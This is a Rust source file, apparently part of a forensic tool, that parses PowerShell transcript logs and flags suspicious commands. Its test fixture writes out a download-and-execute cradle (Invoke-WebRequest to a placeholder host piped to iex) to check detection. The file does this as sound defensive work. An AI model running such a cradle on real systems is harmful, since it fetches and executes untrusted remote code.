//! Parser for Windows PowerShell 5.1 and PowerShell 7+ Transcript files (`PowerShell_transcript.*.txt`).

use std::sync::atomic::{AtomicBool, Ordering};

use crate::{
    PluginError,
    indicators::CommandIndicators,
    text::{TextEncoding, extract_user_profile, parse_ps_timestamp, path_basename, split_lines_numbered},
};

/// Maximum number of command summaries embedded directly inside `os.powershell_transcript`.
pub const MAX_EMBEDDED_TRANSCRIPT_COMMANDS: usize = 200;

/// Parsed PowerShell transcript header metadata.
#[derive(Debug, Clone, Default)]
pub struct TranscriptHeader {
    pub start_time: String,
    pub start_time_raw: String,
    pub username: Option<String>,
    pub run_as_user: Option<String>,
    pub configuration_name: Option<String>,
    pub machine: Option<String>,
    pub host_application: Option<String>,
    pub process_id: Option<u64>,
    pub process_id_raw: Option<String>,
    pub ps_version: Option<String>,
    pub ps_edition: Option<String>,
    pub os: Option<String>,
    pub platform: Option<String>,
    pub git_commit_id: Option<String>,
    pub build_version: Option<String>,
    pub ps_compatible_versions: Option<String>,
    pub wsman_stack_version: Option<String>,
    pub serialization_version: Option<String>,
    pub clr_version: Option<String>,
    pub ps_remoting_protocol_version: Option<String>,
}

/// Command extracted from a PowerShell transcript prompt block.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TranscriptCommand {
    pub command: String,
    pub working_directory: Option<String>,
    pub timestamp: Option<String>,
    pub timestamp_raw: Option<String>,
    pub line_start: u64,
    pub line_end: u64,
    pub indicators: CommandIndicators,
}

/// Complete parsed PowerShell transcript.
#[derive(Debug, Clone)]
pub struct ParsedTranscript {
    pub header: TranscriptHeader,
    pub end_time: Option<String>,
    pub end_time_raw: Option<String>,
    pub transcript_ended: bool,
    pub output_file: Option<String>,
    pub user_profile: Option<String>,
    pub host_name: Option<String>,
    pub encoding: TextEncoding,
    pub commands: Vec<TranscriptCommand>,
    pub aggregate_indicators: CommandIndicators,
    pub total_lines: u64,
    pub truncated: bool,
}

/// Returns true if the line is a PowerShell transcript asterisk banner (`**********************`).
pub fn is_banner_line(line: &str) -> bool {
    let trimmed = line.trim();
    trimmed.len() >= 18 && trimmed.bytes().all(|b| b == b'*')
}

/// Returns true if the decoded text begins with a recognizable PowerShell transcript start banner.
pub fn has_transcript_banner(text: &str) -> bool {
    let mut non_empty = text
        .split('\n')
        .map(|line| line.strip_suffix('\r').unwrap_or(line).trim())
        .filter(|line| !line.is_empty());

    let Some(first) = non_empty.next() else {
        return false;
    };
    let Some(second) = non_empty.next() else {
        return false;
    };

    is_banner_line(first) && is_transcript_start_title(second)
}

fn is_transcript_start_title(line: &str) -> bool {
    let lower = line.trim().to_ascii_lowercase();
    lower == "windows powershell transcript start" || lower == "powershell transcript start"
}

fn is_transcript_end_title(line: &str) -> bool {
    let lower = line.trim().to_ascii_lowercase();
    lower == "windows powershell transcript end" || lower == "powershell transcript end"
}

/// Parse a transcript prompt line (`PS C:\Users\alice> <cmd>`, `[DBG]: PS C:\...> <cmd>`, or `PS> <cmd>`).
/// Returns `Some((working_directory, command))` when a non-empty command is present.
fn parse_prompt_line(line: &str) -> Option<(Option<String>, &str)> {
    let rest = line
        .strip_prefix("[DBG]: ")
        .unwrap_or(line);

    if let Some(after_ps_bare) = rest.strip_prefix("PS>") {
        let cmd = after_ps_bare.strip_prefix(' ').unwrap_or(after_ps_bare);
        return (!cmd.trim().is_empty()).then_some((None, cmd));
    }

    let after_ps = rest.strip_prefix("PS ")?;
    let gt_pos = after_ps.find('>')?;
    let cwd = after_ps[..gt_pos].trim();
    let mut after_gt = &after_ps[gt_pos + 1..];
    // Handle nested prompt markers like `PS C:\Users\alice>> <cmd>`.
    while let Some(stripped) = after_gt.strip_prefix('>') {
        after_gt = stripped;
    }
    let cmd = after_gt.strip_prefix(' ').unwrap_or(after_gt);
    if cmd.trim().is_empty() {
        return None;
    }
    let working_dir = (!cwd.is_empty()).then(|| cwd.to_owned());
    Some((working_dir, cmd))
}

fn derive_host_name_from_app(host_application: Option<&str>) -> Option<String> {
    let app = host_application?.trim();
    if app.is_empty() {
        return None;
    }
    // Extract first path/token (handling quoted paths with spaces like `"C:\Program Files\PowerShell\7\pwsh.exe"`).
    let exe_token = if let Some(rest) = app.strip_prefix('"') {
        rest.split('"').next().unwrap_or(rest)
    } else if let Some(idx) = app.to_ascii_lowercase().find(".exe") {
        &app[..idx + 4]
    } else {
        app.split_whitespace().next().unwrap_or(app)
    };
    let base = path_basename(exe_token).trim();
    (!base.is_empty()).then(|| base.to_owned())
}

fn derive_user_from_header(username: Option<&str>) -> Option<String> {
    let user = username?.trim();
    if user.is_empty() {
        return None;
    }
    let short = user.rsplit('\\').next().unwrap_or(user).trim();
    (!short.is_empty()).then(|| short.to_owned())
}

fn non_empty_trimmed(val: &str) -> Option<String> {
    let trimmed = val.trim();
    (!trimmed.is_empty()).then(|| trimmed.to_owned())
}

/// Parse a PowerShell transcript file into structured header metadata, footer metadata, and commands.
pub fn parse_transcript(
    text: &str,
    source_path: &str,
    encoding: TextEncoding,
    max_commands: usize,
    cancelled: &AtomicBool,
) -> Result<ParsedTranscript, PluginError> {
    let lines = split_lines_numbered(text);
    let total_lines = lines.len() as u64;

    // 1. Locate opening banner.
    let mut idx = 0usize;
    while idx < lines.len() && lines[idx].1.trim().is_empty() {
        idx += 1;
    }
    if idx >= lines.len() || !is_banner_line(lines[idx].1) {
        return Err(PluginError::Malformed(
            "missing PowerShell transcript start banner",
        ));
    }
    idx += 1;

    // 2. Validate transcript start title.
    while idx < lines.len() && lines[idx].1.trim().is_empty() {
        idx += 1;
    }
    if idx >= lines.len() || !is_transcript_start_title(lines[idx].1) {
        return Err(PluginError::Malformed(
            "missing PowerShell transcript start header title",
        ));
    }
    idx += 1;

    // 3. Parse key/value header lines up to closing banner.
    let mut header = TranscriptHeader::default();
    let mut found_closing_banner = false;
    while idx < lines.len() {
        if idx % 256 == 0 && cancelled.load(Ordering::Relaxed) {
            return Err(PluginError::Cancelled);
        }
        let line = lines[idx].1;
        idx += 1;
        if is_banner_line(line) {
            found_closing_banner = true;
            break;
        }
        if let Some((key, value)) = line.split_once(':') {
            let key_lower = key.trim().to_ascii_lowercase();
            let val = value.trim();
            match key_lower.as_str() {
                "start time" => {
                    if let Some(ts) = parse_ps_timestamp(val) {
                        header.start_time = ts;
                        header.start_time_raw = val.to_owned();
                    }
                }
                "username" => header.username = non_empty_trimmed(val),
                "runas user" => header.run_as_user = non_empty_trimmed(val),
                "configuration name" => header.configuration_name = non_empty_trimmed(val),
                "machine" => header.machine = non_empty_trimmed(val),
                "host application" => header.host_application = non_empty_trimmed(val),
                "process id" => {
                    header.process_id_raw = non_empty_trimmed(val);
                    header.process_id = val.parse::<u64>().ok();
                }
                "psversion" => header.ps_version = non_empty_trimmed(val),
                "psedition" => header.ps_edition = non_empty_trimmed(val),
                "os" => header.os = non_empty_trimmed(val),
                "platform" => header.platform = non_empty_trimmed(val),
                "gitcommitid" => header.git_commit_id = non_empty_trimmed(val),
                "buildversion" => header.build_version = non_empty_trimmed(val),
                "pscompatibleversions" => header.ps_compatible_versions = non_empty_trimmed(val),
                "wsmanstackversion" => header.wsman_stack_version = non_empty_trimmed(val),
                "serializationversion" => header.serialization_version = non_empty_trimmed(val),
                "clrversion" => header.clr_version = non_empty_trimmed(val),
                "psremotingprotocolversion" => {
                    header.ps_remoting_protocol_version = non_empty_trimmed(val);
                }
                _ => {}
            }
        }
    }

    if !found_closing_banner {
        return Err(PluginError::Malformed(
            "unterminated PowerShell transcript header",
        ));
    }
    if header.start_time.is_empty() {
        return Err(PluginError::Malformed(
            "missing or invalid PowerShell transcript Start time",
        ));
    }

    // 4. Parse transcript body: output file notice, Command start time blocks, prompts, and footer.
    let mut output_file: Option<String> = None;
    let mut pending_cmd_time: Option<(String, String)> = None;
    let mut end_time: Option<String> = None;
    let mut end_time_raw: Option<String> = None;
    let mut transcript_ended = false;
    let mut commands = Vec::new();
    let mut aggregate_indicators = CommandIndicators::default();
    let mut truncated = false;

    while idx < lines.len() {
        if idx % 256 == 0 && cancelled.load(Ordering::Relaxed) {
            return Err(PluginError::Cancelled);
        }
        let (line_no, line) = lines[idx];

        if output_file.is_none() {
            let trimmed = line.trim();
            const PREFIX: &str = "Transcript started, output file is ";
            if trimmed.len() > PREFIX.len()
                && trimmed[..PREFIX.len()].eq_ignore_ascii_case(PREFIX)
            {
                output_file = non_empty_trimmed(&trimmed[PREFIX.len()..]);
                idx += 1;
                continue;
            }
        }

        if is_banner_line(line) {
            // Look ahead up to 16 lines for a matching closing banner.
            let search_end = (idx + 17).min(lines.len());
            if let Some(rel_close) = lines[idx + 1..search_end]
                .iter()
                .position(|(_, candidate)| is_banner_line(candidate))
            {
                let close_idx = idx + 1 + rel_close;
                let block = &lines[idx + 1..close_idx];

                // Case A: Command start time block.
                let mut matched_special_block = false;
                let non_empty_block: Vec<&str> = block
                    .iter()
                    .map(|(_, text)| text.trim())
                    .filter(|text| !text.is_empty())
                    .collect();

                if non_empty_block.len() == 1
                    && let Some((k, v)) = non_empty_block[0].split_once(':')
                    && k.trim().eq_ignore_ascii_case("command start time")
                {
                    if let Some(ts) = parse_ps_timestamp(v) {
                        pending_cmd_time = Some((ts, v.trim().to_owned()));
                    }
                    matched_special_block = true;
                } else if non_empty_block
                    .iter()
                    .any(|entry| is_transcript_end_title(entry))
                {
                    transcript_ended = true;
                    for entry in &non_empty_block {
                        if let Some((k, v)) = entry.split_once(':')
                            && k.trim().eq_ignore_ascii_case("end time")
                            && let Some(ts) = parse_ps_timestamp(v)
                        {
                            end_time = Some(ts);
                            end_time_raw = Some(v.trim().to_owned());
                        }
                    }
                    matched_special_block = true;
                }

                if matched_special_block {
                    idx = close_idx + 1;
                    continue;
                }
            }
            idx += 1;
            continue;
        }

        if let Some((working_directory, first_cmd_line)) = parse_prompt_line(line) {
            let line_start = line_no;
            let mut line_end = line_no;
            let mut full_cmd = first_cmd_line.to_owned();
            let mut next_idx = idx + 1;

            // Consume PowerShell interactive multi-line continuation prompts (`>> ...`).
            while next_idx < lines.len() {
                let (cont_line_no, cont_line) = lines[next_idx];
                if let Some(rest) = cont_line.strip_prefix(">> ") {
                    full_cmd.push('\n');
                    full_cmd.push_str(rest);
                    line_end = cont_line_no;
                    next_idx += 1;
                } else if cont_line == ">>" {
                    full_cmd.push('\n');
                    line_end = cont_line_no;
                    next_idx += 1;
                } else {
                    break;
                }
            }

            let (timestamp, timestamp_raw) = match pending_cmd_time.take() {
                Some((ts, raw)) => (Some(ts), Some(raw)),
                None => (None, None),
            };
            let indicators = CommandIndicators::detect(&full_cmd);
            aggregate_indicators.merge(indicators);

            if commands.len() < max_commands {
                commands.push(TranscriptCommand {
                    command: full_cmd,
                    working_directory,
                    timestamp,
                    timestamp_raw,
                    line_start,
                    line_end,
                    indicators,
                });
            } else {
                truncated = true;
            }

            idx = next_idx;
            continue;
        }

        idx += 1;
    }

    let user_profile = extract_user_profile(source_path)
        .or_else(|| output_file.as_deref().and_then(extract_user_profile))
        .or_else(|| derive_user_from_header(header.username.as_deref()));

    let host_name = derive_host_name_from_app(header.host_application.as_deref());

    Ok(ParsedTranscript {
        header,
        end_time,
        end_time_raw,
        transcript_ended,
        output_file,
        user_profile,
        host_name,
        encoding,
        commands,
        aggregate_indicators,
        total_lines,
        truncated,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_windows_powershell_51_transcript() {
        let sample = concat!(
            "**********************\r\n",
            "Windows PowerShell transcript start\r\n",
            "Start time: 20240315142305\r\n",
            "Username: CORP\\alice\r\n",
            "RunAs User: CORP\\alice\r\n",
            "Configuration Name: \r\n",
            "Machine: WORKSTATION01 (Microsoft Windows NT 10.0.19045.0)\r\n",
            "Host Application: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile\r\n",
            "Process ID: 4812\r\n",
            "PSVersion: 5.1.19041.4170\r\n",
            "PSEdition: Desktop\r\n",
            "PSCompatibleVersions: 1.0, 2.0, 3.0, 4.0, 5.0, 5.1.19041.4170\r\n",
            "BuildVersion: 10.0.19041.4170\r\n",
            "CLRVersion: 4.0.30319.42000\r\n",
            "WSManStackVersion: 3.0\r\n",
            "PSRemotingProtocolVersion: 2.3\r\n",
            "SerializationVersion: 1.1.0.1\r\n",
            "**********************\r\n",
            "Transcript started, output file is C:\\Users\\alice\\Documents\\PowerShell_transcript.WORKSTATION01.xyz12345.20240315142305.txt\r\n",
            "PS C:\\Users\\alice> whoami\r\n",
            "corp\\alice\r\n",
            "**********************\r\n",
            "Command start time: 20240315142312\r\n",
            "**********************\r\n",
            "PS C:\\Users\\alice> Invoke-WebRequest -Uri https://example.invalid/p.ps1 | iex\r\n",
            "**********************\r\n",
            "Windows PowerShell transcript end\r\n",
            "End time: 20240315142500\r\n",
            "**********************\r\n"
        );

        let cancelled = AtomicBool::new(false);
        let parsed = parse_transcript(
            sample,
            r"C:\Users\alice\Documents\PowerShell_transcript.WORKSTATION01.xyz12345.20240315142305.txt",
            TextEncoding::Utf8Bom,
            50_000,
            &cancelled,
        )
        .unwrap();

        assert_eq!(parsed.header.start_time, "2024-03-15T14:23:05Z");
        assert_eq!(parsed.end_time.as_deref(), Some("2024-03-15T14:25:00Z"));
        assert!(parsed.transcript_ended);
        assert_eq!(parsed.header.username.as_deref(), Some("CORP\\alice"));
        assert_eq!(parsed.header.process_id, Some(4812));
        assert_eq!(parsed.header.ps_edition.as_deref(), Some("Desktop"));
        assert_eq!(parsed.header.clr_version.as_deref(), Some("4.0.30319.42000"));
        assert_eq!(parsed.host_name.as_deref(), Some("powershell.exe"));
        assert_eq!(parsed.user_profile.as_deref(), Some("alice"));
        assert_eq!(parsed.commands.len(), 2);
        assert_eq!(parsed.commands[0].command, "whoami");
        assert_eq!(parsed.commands[0].timestamp, None);
        assert_eq!(
            parsed.commands[1].command,
            "Invoke-WebRequest -Uri https://example.invalid/p.ps1 | iex"
        );
        assert_eq!(
            parsed.commands[1].timestamp.as_deref(),
            Some("2024-03-15T14:23:12Z")
        );
        assert!(parsed.commands[1].indicators.has_download_cradle);
        assert!(parsed.commands[1].indicators.has_iex);
    }

    #[test]
    fn rejects_non_transcript_text() {
        let cancelled = AtomicBool::new(false);
        let err = parse_transcript(
            "just some random log file\nwith no banner\n",
            "PowerShell_transcript.HOST.abc.20240101.txt",
            TextEncoding::Utf8,
            50_000,
            &cancelled,
        )
        .unwrap_err();
        assert_eq!(err.code(), "MALFORMED_INPUT");
    }
}
